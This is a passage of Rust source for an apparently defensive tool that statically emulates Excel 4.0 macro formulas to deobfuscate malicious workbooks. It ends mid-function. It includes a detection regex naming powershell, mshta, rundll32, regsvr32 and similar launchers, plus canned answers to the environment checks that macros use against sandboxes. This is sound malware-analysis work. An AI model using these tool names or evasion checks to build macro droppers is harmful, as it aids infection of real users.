//! Works out what the cells of a workbook hold once its macros have run, without running
//! them.
//!
//! An Excel 4.0 macro seldom holds its command as it is. It joins it from single characters,
//! takes pieces of it from other cells, and writes the formulas that do the work into the
//! sheet while it runs. Here the cells of all sheets are gathered, the formulas of the macro
//! sheets are worked out as far as that can be done from the file alone, and what they build
//! is reported and searched. Nothing is run: a formula that asks for the time, the window or
//! a file has no result, and what depends on it stays as it is written.
//!
//! Also undone here are the ways in which some families of malicious workbooks keep their
//! addresses in the cells of a sheet: as numbers that are character codes, as numbers that
//! say where the character of their row belongs, and as text that is shifted by the digits of
//! another text.

use crate::document::DocumentFeatures;
use crate::xlm::{self, Expr, Sheet, Value};
use regex::Regex;
use std::collections::{HashMap, HashSet};
use std::sync::OnceLock;

/// The most cells of one workbook that are kept.
const MOST_CELLS: usize = 400_000;
/// The most shared texts of one workbook that are kept.
const MOST_TEXTS: usize = 400_000;
/// The longest text that a formula may build.
const LONGEST_TEXT: usize = 1 << 16;
/// How many cells are followed one from the other to work out one formula.
const DEEPEST: usize = 16;
/// How many pieces of formulas are worked out for one workbook.
const MOST_STEPS: usize = 2_000_000;
/// How often the formulas are gone through, as a formula can build another that builds.
const PASSES: usize = 5;
/// The most formulas that are gone through, with those that are built.
const MOST_FORMULAS: usize = 100_000;
/// The most formulas whose result is reported.
const MOST_REPORTED: usize = 200;
/// The most texts that are reported as packed into the cells of one workbook.
const MOST_PACKED: usize = 10;
/// The shortest text that is taken as packed into cells.
const SHORTEST_PACKED: usize = 12;

/// A sheet, a row and a column, which start at 0.
type Place = (usize, u32, u32);

#[derive(Default, Clone)]
struct Cell {
    formula: Option<Expr>,
    value: Option<Value>,
    /// What a macro wrote into the cell.
    written: Option<Value>,
}

struct Page {
    /// How the sheet is called in the report.
    label: String,
    /// Its name in the workbook, in small letters. Empty if it is not known.
    name: String,
    is_macro: bool,
    /// Whether its cells are reported as `R1C1` and not as `A1`.
    numbered: bool,
}

/// The most steps that are followed through the macros of one workbook, over all ways.
const MOST_FOLLOWED: usize = 200_000;
/// How often a macro may be followed two ways, where it asks what cannot be known.
const MOST_WAYS: usize = 24;
/// The most bytes of text that are kept to take back and to repeat what was written while
/// a macro is followed. A loop that makes a text longer keeps every length of it.
const MOST_KEPT: usize = 16 << 20;
/// How many macros that call each other, and loops inside each other, are followed.
const DEEPEST_CALLS: usize = 64;
/// The functions whose call is reported when a macro is followed to it.
const TELLING_CALLS: &[&str] = &[
    "EXEC",
    "CALL",
    "REGISTER",
    "REGISTER.ID",
    "FOPEN",
    "FWRITE",
    "FWRITELN",
    "FILE.DELETE",
    "ALERT",
    "APP.ACTIVATE",
    "OPEN",
    "INITIATE",
    "EXECUTE",
    "SEND.KEYS",
];
/// The functions that end the macro, or Excel.
const ENDING_CALLS: &[&str] = &["HALT", "CLOSE", "QUIT", "FILE.CLOSE", "WORKBOOK.CLOSE"];

/// What a formula does to the workbook when it runs.
#[derive(Clone)]
enum Write {
    Cell(Place, Value),
    Name(String, Value),
}

/// The cells of a workbook.
#[derive(Default)]
pub struct Book {
    pages: Vec<Page>,
    cells: HashMap<Place, Cell>,
    /// The texts that cells share, and the cells that hold one of them by its number.
    texts: Vec<String>,
    sharing: Vec<(Place, usize)>,
    /// The defined names in the order of the workbook, and what they stand for.
    names: Vec<(String, Option<Expr>)>,
    /// The names that a macro sets while it runs.
    set: HashMap<String, Value>,
    /// The sheets in the order of the workbook: the name and the id of the relationship.
    listed: Vec<(String, String)>,
    /// The relationships of the workbook: the id and the part.
    related: Vec<(String, String)>,
    /// For each link to a sheet its number in the order of the workbook.
    links: Vec<usize>,
    full: bool,
    steps: std::cell::Cell<usize>,
    /// While a macro is followed: the system is taken to be an ordinary computer, so that
    /// what a macro asks about it has an answer.
    assumed: std::cell::Cell<bool>,
    /// Whether an answer about the system was used.
    used_assumed: std::cell::Cell<bool>,
}

/// Where a macro goes on after a formula.
enum Flow {
    Next,
    Jump(Place),
    /// Another macro is run, and this one goes on after it.
    Sub(Place),
    Return,
    End,
    /// To the `ELSE`, `ELSE.IF` or `END.IF` of the block that starts here.
    SkipBlock,
    /// To the `END.IF` of the block that the macro is in.
    SkipToEnd,
    /// To after the `NEXT` of the loop.
    SkipLoop,
    /// What is asked cannot be known: each of the formulas is a way to go on. `None` is
    /// to do nothing.
    Choose(Vec<Option<Expr>>),
    /// What a block asks cannot be known: it is entered, and it is skipped.
    ChooseBlock,
}

#[derive(Clone)]
enum Frame {
    Return(Place),
    For {
        start: Place,
        name: String,
        end: f64,
        step: f64,
    },
    While,
}

/// One thing that happened on a way through a macro.
#[derive(Clone)]
enum Event {
    Wrote(Write, Place),
    /// A telling function was reached: the cell, the formula with its pieces put in, and
    /// whether that says more than the formula as it is written.
    Told(Place, String, bool),
}

/// What following the macros gives: the cells that were written with the formula that wrote
/// each, the telling functions that were reached (the cell, the formula with its pieces put
/// in, and the start it was reached from), and lines that say how the macros were followed.
type Found = (
    HashMap<Place, Place>,
    Vec<(Place, String, String)>,
    Vec<String>,
);

/// What is kept while the macros are followed.
#[derive(Default)]
struct Followed {
    steps: usize,
    /// The bytes of the texts that were written.
    kept: usize,
    ways_left: usize,
    ways: usize,
    /// What happened on the way that is followed, and how it is undone.
    events: Vec<Event>,
    undo: Vec<Undo>,
    /// The way on which the most happened.
    best: Vec<Event>,
    best_assumed: bool,
    /// The last row with a formula, for each sheet.
    last_row: HashMap<usize, u32>,
}

enum Undo {
    Cell(Place, Option<Cell>),
    Name(String, Option<Value>),
}

fn number_of(value: &Value) -> Option<f64> {
    match value {
        Value::Number(number) => Some(*number),
        Value::Bool(value) => Some(*value as u8 as f64),
        Value::Text(text) if text.trim().is_empty() => Some(0.0),
        Value::Text(text) => text.trim().parse().ok(),
    }
}

fn text_of(value: &Value) -> String {
    match value {
        Value::Number(number) => xlm::number_text(*number),
        Value::Text(text) => text.clone(),
        Value::Bool(true) => "TRUE".into(),
        Value::Bool(false) => "FALSE".into(),
    }
}

fn truth_of(value: &Value) -> Option<bool> {
    match value {
        Value::Bool(value) => Some(*value),
        Value::Number(number) => Some(*number != 0.0),
        Value::Text(text) if text.eq_ignore_ascii_case("true") => Some(true),
        Value::Text(text) if text.eq_ignore_ascii_case("false") => Some(false),
        Value::Text(_) => None,
    }
}

/// The texts that stand in a formula as they are.
fn texts_in<'a>(formula: &'a Expr, found: &mut Vec<&'a str>) {
    match formula {
        Expr::Value(Value::Text(text)) => found.push(text),
        Expr::Unary(_, inner) => texts_in(inner, found),
        Expr::Binary(_, left, right) => {
            texts_in(left, found);
            texts_in(right, found);
        }
        Expr::Join(pieces) | Expr::Call(_, pieces) => {
            pieces.iter().for_each(|piece| texts_in(piece, found))
        }
        _ => {}
    }
}

/// Whether a text that came out of numbers is an address or a command. Numbers are in
/// every workbook, and any run of them gives some text.
fn telling(text: &str) -> bool {
    static WORDS: OnceLock<Regex> = OnceLock::new();
    WORDS
        .get_or_init(|| {
            Regex::new(r"(?i)https?://|powershell|mshta|rundll32|regsvr32|wscript|cscript|cmd(\.exe)? /|urlmon")
                .expect("a fixed pattern")
        })
        .is_match(text)
}

/// Whether a text names hosts with paths, as a list of addresses without their start does.
fn names_hosts(text: &str) -> bool {
    static HOSTS: OnceLock<Regex> = OnceLock::new();
    HOSTS
        .get_or_init(|| {
            Regex::new(r"(?i)\b[a-z0-9][a-z0-9-]{2,}(\.[a-z0-9-]+)*\.[a-z]{2,10}(:\d+)?/[a-z0-9_\-./?=&%]{4,}")
                .expect("a fixed pattern")
        })
        .is_match(text)
}

impl Book {
    /// The number of the sheet with this label. A sheet that is not known yet is added.
    /// `name` is its name in the workbook, if the file says it where the sheet is.
    pub fn sheet(&mut self, label: &str, name: &str, is_macro: bool, numbered: bool) -> usize {
        if let Some(known) = self.pages.iter().position(|page| page.label == label) {
            return known;
        }
        self.pages.push(Page {
            label: label.to_string(),
            name: name.to_lowercase(),
            is_macro,
            numbered,
        });
        self.pages.len() - 1
    }

    fn cell(&mut self, place: Place) -> Option<&mut Cell> {
        if self.cells.len() >= MOST_CELLS && !self.cells.contains_key(&place) {
            self.full = true;
            return None;
        }
        Some(self.cells.entry(place).or_default())
    }

    /// Notes the value of a cell.
    pub fn value(&mut self, place: Place, value: Value) {
        if let Some(cell) = self.cell(place) {
            cell.value = Some(value);
        }
    }

    /// Notes the formula of a cell.
    pub fn formula(&mut self, place: Place, formula: Expr) {
        if let Some(cell) = self.cell(place) {
            cell.formula = Some(formula);
        }
    }

    /// Notes that a cell holds the shared text with this number.
    pub fn shares(&mut self, place: Place, number: usize) {
        if self.sharing.len() < MOST_CELLS {
            self.sharing.push((place, number));
        }
    }

    /// Adds a text to those that cells share.
    pub fn text(&mut self, text: String) {
        if self.texts.len() < MOST_TEXTS {
            self.texts.push(text.chars().take(LONGEST_TEXT).collect());
        }
    }

    /// Adds a defined name, and what it stands for if that is known.
    pub fn name(&mut self, name: &str, meaning: Option<Expr>) {
        self.names.push((name.to_lowercase(), meaning));
    }

    /// Adds a sheet to the list of the workbook, with the id of its relationship if it
    /// has one.
    pub fn list(&mut self, name: &str, id: &str) {
        self.listed.push((name.to_lowercase(), id.to_string()));
    }

    /// Notes which part a relationship of the workbook points to.
    pub fn relate(&mut self, id: &str, part: &str) {
        self.related.push((id.to_string(), part.to_lowercase()));
    }

    /// Adds a link to a sheet, by the number of the sheet in the list of the workbook.
    pub fn link(&mut self, sheet: usize) {
        self.links.push(sheet);
    }

    /// How a cell is called in the report.
    fn place(&self, place: Place) -> String {
        let page = &self.pages[place.0];
        match page.numbered {
            true => format!("{} R{}C{}", page.label, place.1 + 1, place.2 + 1),
            false => format!("{} {}{}", page.label, xlm::column(place.2), place.1 + 1),
        }
    }

    /// The sheet that a reference names, seen from the sheet `here`.
    fn page_of(&self, sheet: &Sheet, here: usize) -> Option<usize> {
        let name = match sheet {
            Sheet::Same => return Some(here),
            Sheet::Named(name) => name.to_lowercase(),
            Sheet::Linked(link) => self.listed.get(*self.links.get(*link)?)?.0.clone(),
        };
        self.pages
            .iter()
            .position(|page| !page.name.is_empty() && page.name == name)
    }

    /// The value of a cell: what its formula gives, or else what the file says it held
    /// when it was saved. A cell that is not there is empty.
    fn cell_value(&self, place: Place, depth: usize) -> Option<Value> {
        let Some(cell) = self.cells.get(&place) else {
            return Some(Value::Text(String::new()));
        };
        if depth >= DEEPEST {
            return None;
        }
        cell.formula
            .as_ref()
            .and_then(|formula| self.eval(formula, place.0, depth + 1))
            .or(cell.value.clone())
    }

    /// What a formula gives, if that can be told from the file. `here` is the sheet it is in.
    fn eval(&self, formula: &Expr, here: usize, depth: usize) -> Option<Value> {
        self.steps.set(self.steps.get() + 1);
        if self.steps.get() > MOST_STEPS {
            return None;
        }
        let number = |piece: &Expr| self.eval(piece, here, depth).as_ref().and_then(number_of);
        let text = |piece: &Expr| self.eval(piece, here, depth).as_ref().map(text_of);
        match formula {
            Expr::Value(value) => Some(value.clone()),
            Expr::Missing | Expr::Unknown => None,
            Expr::Cell { sheet, row, column } => {
                self.cell_value((self.page_of(sheet, here)?, *row, *column), depth)
            }
            Expr::Name(name) => self.named(&name.to_lowercase(), here, depth),
            Expr::Defined(number) => {
                let name = &self.names.get(number.checked_sub(1)?)?.0;
                self.named(name, here, depth)
            }
            Expr::Unary(sign, inner) => {
                let inner = number(inner)?;
                Some(Value::Number(match sign {
                    '-' => -inner,
                    '%' => inner / 100.0,
                    _ => inner,
                }))
            }
            Expr::Binary(sign, left, right) => {
                let (left, right) = (
                    self.eval(left, here, depth)?,
                    self.eval(right, here, depth)?,
                );
                let numbers = number_of(&left).zip(number_of(&right));
                // Two texts are compared as texts, all else as numbers
                let order = match (&left, &right) {
                    (Value::Text(left), Value::Text(right)) => {
                        Some(left.to_lowercase().cmp(&right.to_lowercase()))
                    }
                    _ => numbers.and_then(|(left, right)| left.partial_cmp(&right)),
                };
                Some(match *sign {
                    "+" => Value::Number(numbers?.0 + numbers?.1),
                    "-" => Value::Number(numbers?.0 - numbers?.1),
                    "*" => Value::Number(numbers?.0 * numbers?.1),
                    "/" if numbers?.1 != 0.0 => Value::Number(numbers?.0 / numbers?.1),
                    "^" => Value::Number(numbers?.0.powf(numbers?.1)),
                    "=" => Value::Bool(order?.is_eq()),
                    "<>" => Value::Bool(order?.is_ne()),
                    "<" => Value::Bool(order?.is_lt()),
                    "<=" => Value::Bool(order?.is_le()),
                    ">" => Value::Bool(order?.is_gt()),
                    ">=" => Value::Bool(order?.is_ge()),
                    _ => return None,
                })
            }
            Expr::Join(pieces) => {
                let mut whole = String::new();
                for piece in pieces {
                    whole.push_str(&text(piece)?);
                    if whole.len() > LONGEST_TEXT {
                        return None;
                    }
                }
                Some(Value::Text(whole))
            }
            Expr::Call(name, arguments) => {
                let argument =
                    |at: usize| arguments.get(at).filter(|piece| **piece != Expr::Missing);
                let first_number = || number(argument(0)?);
                let first_text = || text(argument(0)?);
                // A count of characters, which is 1 if it is left out
                let count = |at: usize| match argument(at) {
                    Some(piece) => number(piece)
                        .filter(|count| *count >= 0.0)
                        .map(|count| count as usize),
                    None => Some(1),
                };
                Some(match name.as_str() {
                    "CHAR" | "UNICHAR" => {
                        let code = first_number()? as u32;
                        let most = if name == "CHAR" { 255 } else { 0x10ffff };
                        Value::Text(
                            char::from_u32(code)
                                .filter(|_| (1..=most).contains(&code))?
                                .into(),
                        )
                    }
                    "CODE" | "UNICODE" => {
                        Value::Number(first_text()?.chars().next()? as u32 as f64)
                    }
                    "MID" => {
                        let start = (number(argument(1)?)? as usize).checked_sub(1)?;
                        Value::Text(first_text()?.chars().skip(start).take(count(2)?).collect())
                    }
                    "LEFT" => Value::Text(first_text()?.chars().take(count(1)?).collect()),
                    "RIGHT" => {
                        let whole: Vec<char> = first_text()?.chars().collect();
                        let from = whole.len().saturating_sub(count(1)?);
                        Value::Text(whole[from..].iter().collect())
                    }
                    "LEN" => Value::Number(first_text()?.chars().count() as f64),
                    "UPPER" => Value::Text(first_text()?.to_uppercase()),
                    "LOWER" => Value::Text(first_text()?.to_lowercase()),
                    "TRIM" => Value::Text(
                        first_text()?
                            .split(' ')
                            .filter(|word| !word.is_empty())
                            .collect::<Vec<_>>()
                            .join(" "),
                    ),
                    "T" => match self.eval(argument(0)?, here, depth)? {
                        Value::Text(text) => Value::Text(text),
                        _ => Value::Text(String::new()),
                    },
                    "N" | "VALUE" => Value::Number(first_number()?),
                    "INT" => Value::Number(first_number()?.floor()),
                    "ABS" => Value::Number(first_number()?.abs()),
                    "ROUND" => {
                        let scale = 10f64.powi(number(argument(1)?)? as i32);
                        Value::Number((first_number()? * scale).round() / scale)
                    }
                    "MOD" => {
                        let (value, by) = (first_number()?, number(argument(1)?)?);
                        Value::Number((by != 0.0).then(|| value - by * (value / by).floor())?)
                    }
                    "SUM" => {
                        let mut sum = 0.0;
                        for piece in arguments {
                            sum += number(piece)?;
                        }
                        Value::Number(sum)
                    }
                    "CONCATENATE" => return self.eval(&Expr::Join(arguments.clone()), here, depth),
                    "REPT" => {
                        let (piece, times) = (first_text()?, number(argument(1)?)? as usize);
                        Value::Text(
                            (piece.len().checked_mul(times)? <= LONGEST_TEXT)
                                .then(|| piece.repeat(times))?,
                        )
                    }
                    "SUBSTITUTE" if arguments.len() == 3 => {
                        let old = text(argument(1)?)?;
                        Value::Text(match old.is_empty() {
                            true => first_text()?,
                            false => first_text()?.replace(&old, &text(argument(2)?)?),
                        })
                    }
                    "REPLACE" => {
                        let whole: Vec<char> = first_text()?.chars().collect();
                        let start = (number(argument(1)?)? as usize)
                            .checked_sub(1)?
                            .min(whole.len());
                        let end = start.saturating_add(count(2)?).min(whole.len());
                        let mut replaced: String = whole[..start].iter().collect();
                        replaced.push_str(&text(argument(3)?)?);
                        replaced.extend(&whole[end..]);
                        Value::Text(replaced)
                    }
                    "AND" | "OR" => {
                        let mut all = name == "AND";
                        for piece in arguments {
                            let truth = truth_of(&self.eval(piece, here, depth)?)?;
                            all = match name.as_str() {
                                "AND" => all && truth,
                                _ => all || truth,
                            };
                        }
                        Value::Bool(all)
                    }
                    "SEARCH" | "FIND" => {
                        let (wanted, whole) = (first_text()?, text(argument(1)?)?);
                        let (wanted, whole) = match name.as_str() {
                            "SEARCH" => (wanted.to_lowercase(), whole.to_lowercase()),
                            _ => (wanted, whole),
                        };
                        let at = whole.find(&wanted)?;
                        Value::Number((whole[..at].chars().count() + 1) as f64)
                    }
                    // Whether a text is in another is asked as whether its place is a number
                    "ISNUMBER" | "ISERROR" | "ISERR" => {
                        let is_number = match argument(0)? {
                            Expr::Call(inner, pieces)
                                if matches!(inner.as_str(), "SEARCH" | "FIND")
                                    && pieces.len() >= 2 =>
                            {
                                let (wanted, whole) = (text(&pieces[0])?, text(&pieces[1])?);
                                match inner.as_str() {
                                    "SEARCH" => {
                                        whole.to_lowercase().contains(&wanted.to_lowercase())
                                    }
                                    _ => whole.contains(&wanted),
                                }
                            }
                            piece => matches!(self.eval(piece, here, depth)?, Value::Number(_)),
                        };
                        Value::Bool(is_number == (name == "ISNUMBER"))
                    }
                    "MAX" | "MIN" => {
                        let mut found: Option<f64> = None;
                        for piece in arguments {
                            let value = number(piece)?;
                            found = Some(match (found, name.as_str()) {
                                (None, _) => value,
                                (Some(before), "MAX") => before.max(value),
                                (Some(before), _) => before.min(value),
                            });
                        }
                        Value::Number(found?)
                    }
                    // What a macro asks about the system has an answer only while it is
                    // followed: that of an ordinary computer on which the file was opened
                    "GET.WORKSPACE" if self.assumed.get() => {
                        let answer = match first_number()? as i64 {
                            1 => Value::Text("Windows (32-bit) NT 10.00".into()),
                            2 => Value::Text("16.0".into()),
                            13 => Value::Number(1536.0),
                            14 => Value::Number(864.0),
                            19 | 42 => Value::Bool(true),
                            31 => Value::Bool(false),
                            _ => return None,
                        };
                        self.used_assumed.set(true);
                        answer
                    }
                    "GET.WINDOW" if self.assumed.get() => {
                        let answer = match first_number()? as i64 {
                            7 => Value::Bool(false),
                            20 => Value::Bool(true),
                            23 => Value::Number(3.0),
                            _ => return None,
                        };
                        self.used_assumed.set(true);
                        answer
                    }
                    "TRUE" => Value::Bool(true),
                    "FALSE" => Value::Bool(false),
                    "NOT" => Value::Bool(!truth_of(&self.eval(argument(0)?, here, depth)?)?),
                    "IF" => {
                        let chosen = match truth_of(&self.eval(argument(0)?, here, depth)?)? {
                            true => 1,
                            false => 2,
                        };
                        return self.eval(argument(chosen)?, here, depth);
                    }
                    _ => return None,
                })
            }
        }
    }

    /// The value of a name: what a macro set it to, or what the workbook says it stands for.
    fn named(&self, name: &str, here: usize, depth: usize) -> Option<Value> {
        if let Some(value) = self.set.get(name) {
            return Some(value.clone());
        }
        if depth >= DEEPEST {
            return None;
        }
        let meaning = self
            .names
            .iter()
            .find(|known| known.0 == name)?
            .1
            .as_ref()?;
        self.eval(meaning, here, depth + 1)
    }

    /// The cell that a formula writes to.
    fn target(&self, piece: Option<&Expr>, here: usize) -> Option<Place> {
        match piece? {
            Expr::Cell { sheet, row, column } => Some((self.page_of(sheet, here)?, *row, *column)),
            Expr::Name(name) => self.place_named(&name.to_lowercase(), here),
            Expr::Defined(number) => {
                let name = &self.names.get(number.checked_sub(1)?)?.0;
                self.place_named(name, here)
            }
            _ => None,
        }
    }

    /// The cell that a defined name stands for.
    fn place_named(&self, name: &str, here: usize) -> Option<Place> {
        match self
            .names
            .iter()
            .find(|known| known.0 == name)?
            .1
            .as_ref()?
        {
            Expr::Cell { sheet, row, column } => Some((self.page_of(sheet, here)?, *row, *column)),
            _ => None,
        }
    }

    /// Does what a formula writes. `true` if the workbook is other than before. What is
    /// changed is noted in `undo`, if that is given, so that it can be taken back.
    fn apply(&mut self, write: &Write, undo: Option<&mut Vec<Undo>>) -> Option<bool> {
        match write {
            Write::Name(name, value) => {
                if self.set.get(name) == Some(value) {
                    return Some(false);
                }
                let before = self.set.insert(name.clone(), value.clone());
                if let Some(undo) = undo {
                    undo.push(Undo::Name(name.clone(), before));
                }
                Some(false)
            }
            Write::Cell(target, value) => {
                let before = self.cells.get(target).cloned();
                let cell = self.cell(*target)?;
                if cell.written.as_ref() == Some(value) {
                    return Some(false);
                }
                // A text that starts with `=` is a formula
                let formula = match value {
                    Value::Text(text) if text.starts_with('=') => {
                        xlm::parse(text, Some((target.1, target.2)))
                    }
                    _ => None,
                };
                let is_formula = formula.is_some();
                cell.value = (!is_formula).then(|| value.clone());
                cell.formula = formula;
                cell.written = Some(value.clone());
                if let Some(undo) = undo {
                    undo.push(Undo::Cell(*target, before));
                }
                Some(is_formula)
            }
        }
    }

    fn take_back(&mut self, followed: &mut Followed, events: usize, undo: usize) {
        followed.events.truncate(events);
        while followed.undo.len() > undo {
            match followed.undo.pop().expect("checked") {
                Undo::Cell(place, Some(cell)) => {
                    self.cells.insert(place, cell);
                }
                Undo::Cell(place, None) => {
                    self.cells.remove(&place);
                }
                Undo::Name(name, Some(value)) => {
                    self.set.insert(name, value);
                }
                Undo::Name(name, None) => {
                    self.set.remove(&name);
                }
            }
        }
    }

    /// The function that the formula of a cell calls.
    fn head(&self, place: Place) -> Option<&str> {
        match self.cells.get(&place)?.formula.as_ref()? {
            Expr::Call(name, _) => Some(name.as_str()),
            _ => None,
        }
    }

    /// Whether a formula does something when it is reached, other than give a value.
    fn acts(formula: &Expr) -> bool {
        match formula {
            Expr::Call(name, arguments) => {
                matches!(
                    name.as_str(),
                    "GOTO"
                        | "RUN"
                        | "RETURN"
                        | "FORMULA"
                        | "FORMULA.FILL"
                        | "FORMULA.ARRAY"
                        | "SET.VALUE"
                        | "SET.NAME"
                ) || TELLING_CALLS.contains(&name.as_str())
                    || ENDING_CALLS.contains(&name.as_str())
                    || arguments.iter().any(Self::acts)
            }
            Expr::Unary(_, inner) => Self::acts(inner),
            Expr::Binary(_, left, right) => Self::acts(left) || Self::acts(right),
            Expr::Join(pieces) => pieces.iter().any(Self::acts),
            _ => false,
        }
    }

    /// The telling functions that a formula calls, as formulas with their pieces put in.
    fn told(&self, formula: &Expr, place: Place, followed: &mut Followed) {
        match formula {
            Expr::Call(name, arguments) => {
                if TELLING_CALLS.contains(&name.as_str()) {
                    let shown = xlm::show(&self.resolved(formula, place.0));
                    let says_more = shown != xlm::show(formula);
                    followed.events.push(Event::Told(place, shown, says_more));
                }
                arguments
                    .iter()
                    .for_each(|piece| self.told(piece, place, followed));
            }
            Expr::Unary(_, inner) => self.told(inner, place, followed),
            Expr::Binary(_, left, right) => {
                self.told(left, place, followed);
                self.told(right, place, followed);
            }
            Expr::Join(pieces) => pieces
                .iter()
                .for_each(|piece| self.told(piece, place, followed)),
            _ => {}
        }
    }

    /// Does what one formula of a macro does, and says where the macro goes on.
    fn step(
        &mut self,
        formula: &Expr,
        place: Place,
        frames: &mut Vec<Frame>,
        followed: &mut Followed,
    ) -> Flow {
        let here = place.0;
        if let Expr::Call(name, arguments) = formula {
            let truth = |book: &Book, at: usize| {
                arguments
                    .get(at)
                    .and_then(|piece| book.eval(piece, here, 0))
                    .as_ref()
                    .and_then(truth_of)
            };
            let number = |book: &Book, at: usize| {
                arguments
                    .get(at)
                    .filter(|piece| **piece != Expr::Missing)
                    .and_then(|piece| book.eval(piece, here, 0))
                    .as_ref()
                    .and_then(number_of)
            };
            match name.as_str() {
                "GOTO" => {
                    return match self.target(arguments.first(), here) {
                        Some(to) => Flow::Jump(to),
                        None => Flow::End,
                    }
                }
                "RUN" => {
                    return match self.target(arguments.first(), here) {
                        Some(to) => Flow::Sub(to),
                        None => Flow::Next,
                    }
                }
                "RETURN" => return Flow::Return,
                _ if ENDING_CALLS.contains(&name.as_str()) => return Flow::End,
                "IF" if arguments.len() == 1 => {
                    return match truth(self, 0) {
                        Some(true) => Flow::Next,
                        Some(false) => Flow::SkipBlock,
                        None => Flow::ChooseBlock,
                    }
                }
                "IF" => {
                    let piece = |at: usize| {
                        arguments
                            .get(at)
                            .filter(|piece| **piece != Expr::Missing)
                            .cloned()
                    };
                    return match truth(self, 0) {
                        Some(true) => match piece(1) {
                            Some(chosen) => self.step(&chosen, place, frames, followed),
                            None => Flow::Next,
                        },
                        Some(false) => match piece(2) {
                            Some(chosen) => self.step(&chosen, place, frames, followed),
                            None => Flow::Next,
                        },
                        // Two ways only if it matters which is taken
                        None if arguments.iter().skip(1).any(Self::acts) => {
                            Flow::Choose(vec![piece(1), piece(2)])
                        }
                        None => Flow::Next,
                    };
                }
                "ELSE" | "ELSE.IF" => return Flow::SkipToEnd,
                "END.IF" => return Flow::Next,
                "WHILE" => {
                    return match truth(self, 0) {
                        Some(true) if frames.len() < DEEPEST_CALLS => {
                            frames.push(Frame::While);
                            Flow::Next
                        }
                        _ => Flow::SkipLoop,
                    }
                }
                "FOR" => {
                    let counter = arguments
                        .first()
                        .and_then(|piece| self.eval(piece, here, 0))
                        .map(|value| text_of(&value).to_lowercase());
                    let (from, to) = (number(self, 1), number(self, 2));
                    let by = match arguments.get(3) {
                        Some(piece) if *piece != Expr::Missing => number(self, 3),
                        _ => Some(1.0),
                    };
                    let (Some(counter), Some(from), Some(to), Some(by)) = (counter, from, to, by)
                    else {
                        return Flow::SkipLoop;
                    };
                    if by == 0.0
                        || (by > 0.0 && from > to)
                        || (by < 0.0 && from < to)
                        || frames.len() >= DEEPEST_CALLS
                    {
                        return Flow::SkipLoop;
                    }
                    let write = Write::Name(counter.clone(), Value::Number(from));
                    self.apply(&write, Some(&mut followed.undo));
                    frames.push(Frame::For {
                        start: place,
                        name: counter,
                        end: to,
                        step: by,
                    });
                    return Flow::Next;
                }
                "FOR.CELL" => return Flow::SkipLoop,
                "BREAK" => {
                    while let Some(frame) = frames.pop() {
                        if !matches!(frame, Frame::Return(_)) {
                            break;
                        }
                    }
                    return Flow::SkipLoop;
                }
                "NEXT" => {
                    return match frames.last().cloned() {
                        Some(Frame::For {
                            start,
                            name,
                            end,
                            step,
                        }) => {
                            let now = self.set.get(&name).and_then(number_of).unwrap_or(end) + step;
                            if (step > 0.0 && now <= end) || (step < 0.0 && now >= end) {
                                let write = Write::Name(name, Value::Number(now));
                                self.apply(&write, Some(&mut followed.undo));
                                Flow::Jump((start.0, start.1 + 1, start.2))
                            } else {
                                frames.pop();
                                Flow::Next
                            }
                        }
                        // The loop is asked again whether it goes on
                        Some(Frame::While) => {
                            frames.pop();
                            match self.loop_start(place) {
                                Some(start) => Flow::Jump(start),
                                None => Flow::Next,
                            }
                        }
                        _ => Flow::Next,
                    };
                }
                _ => {}
            }
        }
        // All else: what it writes is written, and what it calls is noted
        self.told(formula, place, followed);
        let mut writes = Vec::new();
        self.effects(formula, here, &mut writes);
        for write in writes {
            if let Write::Cell(_, Value::Text(text)) | Write::Name(_, Value::Text(text)) = &write {
                // Kept twice: to take back, and to repeat
                followed.kept += 2 * text.len();
                if followed.kept > MOST_KEPT {
                    followed.steps = MOST_FOLLOWED;
                    return Flow::End;
                }
            }
            if self.apply(&write, Some(&mut followed.undo)).is_some() {
                followed.events.push(Event::Wrote(write, place));
            }
        }
        Flow::Next
    }

    /// The `WHILE` that the `NEXT` in a cell belongs to.
    fn loop_start(&self, next: Place) -> Option<Place> {
        let mut inside = 0;
        for row in (0..next.1).rev().take(10_000) {
            match self.head((next.0, row, next.2)) {
                Some("NEXT") => inside += 1,
                Some("WHILE" | "FOR" | "FOR.CELL") if inside > 0 => inside -= 1,
                Some("WHILE") => return Some((next.0, row, next.2)),
                Some("FOR" | "FOR.CELL") => return None,
                _ => {}
            }
        }
        None
    }

    /// The cell below `place` at which a block or a loop that starts there ends: for a
    /// block the next `ELSE`, `ELSE.IF` or `END.IF` (only `END.IF` if `to_end`), for a loop
    /// its `NEXT`. Blocks and loops inside it are passed over.
    fn end_of(&self, place: Place, of_loop: bool, to_end: bool, last_row: u32) -> Option<Place> {
        let mut inside = 0;
        for row in place.1 + 1..=last_row {
            let at = (place.0, row, place.2);
            let Some(head) = self.head(at) else {
                continue;
            };
            let single_if = || match self.cells.get(&at).and_then(|cell| cell.formula.as_ref()) {
                Some(Expr::Call(_, arguments)) => arguments.len() == 1,
                _ => false,
            };
            match (of_loop, head) {
                (true, "FOR" | "WHILE" | "FOR.CELL") => inside += 1,
                (true, "NEXT") if inside > 0 => inside -= 1,
                (true, "NEXT") => return Some(at),
                (false, "IF") if single_if() => inside += 1,
                (false, "END.IF") if inside > 0 => inside -= 1,
                (false, "END.IF") => return Some(at),
                (false, "ELSE" | "ELSE.IF") if inside == 0 && !to_end => return Some(at),
                _ => {}
            }
        }
        None
    }

    /// Follows a macro from a cell on, down its column and wherever it goes, until it
    /// ends. Where it asks what cannot be known, each way is followed in turn.
    fn follow(
        &mut self,
        mut place: Place,
        mut frames: Vec<Frame>,
        mut first: Option<Flow>,
        followed: &mut Followed,
    ) {
        loop {
            followed.steps += 1;
            let last_row = followed.last_row.get(&place.0).copied().unwrap_or(0);
            if followed.steps > MOST_FOLLOWED || place.1 > last_row {
                break;
            }
            let flow = match first.take() {
                Some(flow) => flow,
                None => match self.cells.get(&place).and_then(|cell| cell.formula.clone()) {
                    Some(formula) => self.step(&formula, place, &mut frames, followed),
                    None => Flow::Next,
                },
            };
            let below = (place.0, place.1 + 1, place.2);
            match flow {
                Flow::Next => place = below,
                Flow::Jump(to) => place = to,
                Flow::Sub(to) => {
                    if frames.len() < DEEPEST_CALLS {
                        frames.push(Frame::Return(below));
                    }
                    place = to;
                }
                Flow::Return => {
                    let mut back = None;
                    while let Some(frame) = frames.pop() {
                        if let Frame::Return(to) = frame {
                            back = Some(to);
                            break;
                        }
                    }
                    match back {
                        Some(to) => place = to,
                        None => break,
                    }
                }
                Flow::End => break,
                Flow::SkipBlock | Flow::SkipToEnd => {
                    let to_end = matches!(flow, Flow::SkipToEnd);
